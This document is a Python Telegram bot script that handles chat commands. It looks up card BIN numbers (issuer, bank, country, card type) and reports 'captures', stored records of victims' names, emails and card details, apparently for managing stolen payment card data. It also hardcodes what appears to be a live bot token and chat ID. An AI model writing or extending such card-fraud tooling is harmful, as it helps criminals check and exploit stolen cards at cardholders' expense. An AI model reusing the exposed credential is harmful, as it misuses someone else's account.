import requests, json, time, os

TOKEN = "8863503952:AAFYubWlQNZxYcMtjOyYDaaHU6QcUqzskJk"
CHAT = "9043059830"
FILE = os.path.expanduser("~/captures.json")

def load():
    if os.path.exists(FILE):
        with open(FILE) as f:
            return json.load(f)
    return []

def save(data):
    with open(FILE, "w") as f:
        json.dump(data, f)

def send(text):
    requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage",
                  json={"chat_id": CHAT, "text": text})

def get_updates(offset=0):
    r = requests.get(f"https://api.telegram.org/bot{TOKEN}/getUpdates",
                     params={"offset": offset, "timeout": 30})
    return r.json().get("result", [])

def handle(text):
    parts = text.split()
    if not parts:
        return
    cmd = parts[0].lower()
    if cmd == "bin" and len(parts) > 1:
        bin_num = parts[1][:6]
        r = requests.get(f"https://lookup.binlist.net/{bin_num}")
        if r.status_code == 200:
            d = r.json()
            send(f"BIN {bin_num}: {d.get('scheme','?')} {d.get('brand','?')} | {d.get('bank',{}).get('name','?')} | {d.get('country',{}).get('name','?')} | {d.get('type','?')}")
        else:
            send(f"BIN {bin_num}: not found")
    elif cmd == "last":
        data = load()
        if data:
            last = data[-1]
            send(f"Last: {last.get('name','?')} | {last.get('email','?')} | card {last.get('card','?')} | {last.get('time','?')}")
        else:
            send("No captures yet")
    elif cmd == "digest":
        data = load()
        send(f"Total captures: {len(data)}")
    elif cmd == "capture":
        data = load()
        data.append({"text": text, "time": time.strftime("%Y-%m-%d %H:%M")})
        save(data)
        send(f"Captured: {text}")
    else:
        send(f"Got: {text}")

offset = 0
send("Bot online")
while True:
    try:
        updates = get_updates(offset)
        for u in updates:
            offset = u["update_id"] + 1
            msg = u.get("message", {})
            text = msg.get("text", "")
            if text:
                handle(text)
        time.sleep(2)
    except Exception as e:
        send(f"Error: {e}")
        time.sleep(10)
